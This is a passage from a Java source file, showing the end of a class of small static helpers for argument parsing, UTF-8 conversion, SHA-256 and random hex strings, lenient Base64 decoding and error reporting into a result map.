            try { return new String(b, "UTF-8"); } catch (Throwable t) { return new String(b); }
        }
        String s = String.valueOf(v);
        return s.length() == 0 ? def : s;
    }

    private static int argInt(Map args, String key, int def) {
        String s = argStr(args, key, "").trim();
        if (s.length() == 0) return def;
        try { return Integer.parseInt(s); } catch (Throwable ignored) { return def; }
    }

    private static long parseLongSafe(String s, long def) {
        if (s == null || s.trim().length() == 0) return def;
        try { return Long.parseLong(s.trim()); } catch (Throwable ignored) { return def; }
    }

    private static byte[] utf8Bytes(String s) {
        if (s == null) return new byte[0];
        try { return s.getBytes("UTF-8"); } catch (Throwable t) { return s.getBytes(); }
    }

    private static String sha256Hex(byte[] data) throws Exception {
        MessageDigest md = MessageDigest.getInstance("SHA-256");
        byte[] digest = md.digest(data);
        StringBuffer sb = new StringBuffer(digest.length * 2);
        for (int i = 0; i < digest.length; i++) {
            int b = digest[i] & 0xFF;
            sb.append(HEX.charAt((b >>> 4) & 0x0F)).append(HEX.charAt(b & 0x0F));
        }
        return sb.toString();
    }

    private static String randomHex(int numBytes) {
        byte[] b = new byte[numBytes];
        new SecureRandom().nextBytes(b);
        StringBuffer sb = new StringBuffer(numBytes * 2);
        for (int i = 0; i < b.length; i++) {
            int v = b[i] & 0xFF;
            sb.append(HEX.charAt((v >>> 4) & 0x0F)).append(HEX.charAt(v & 0x0F));
        }
        return sb.toString();
    }

    private static byte[] decodeBase64Lenient(String s) {
        if (s == null) return null;
        ByteArrayOutputStream out = new ByteArrayOutputStream((s.length() * 3) / 4);
        int buf = 0;
        int bits = 0;
        for (int i = 0; i < s.length(); i++) {
            char c = s.charAt(i);
            if (c == '=' || c == ' ' || c == '\r' || c == '\n' || c == '\t') continue;
            int v = -1;
            if (c >= 'A' && c <= 'Z') v = c - 'A';
            else if (c >= 'a' && c <= 'z') v = 26 + (c - 'a');
            else if (c >= '0' && c <= '9') v = 52 + (c - '0');
            else if (c == '+' || c == '-') v = 62;
            else if (c == '/' || c == '_') v = 63;
            else return null;
            buf = (buf << 6) | v;
            bits += 6;
            if (bits >= 8) {
                bits -= 8;
                out.write((buf >>> bits) & 0xFF);
            }
        }
        return out.toByteArray();
    }

    private static void setErr(Map out, String code, String msg) {
        out.put("ok", "0");
        out.put("error_code", code);
        out.put("error_message", msg != null ? msg : code);
    }
}
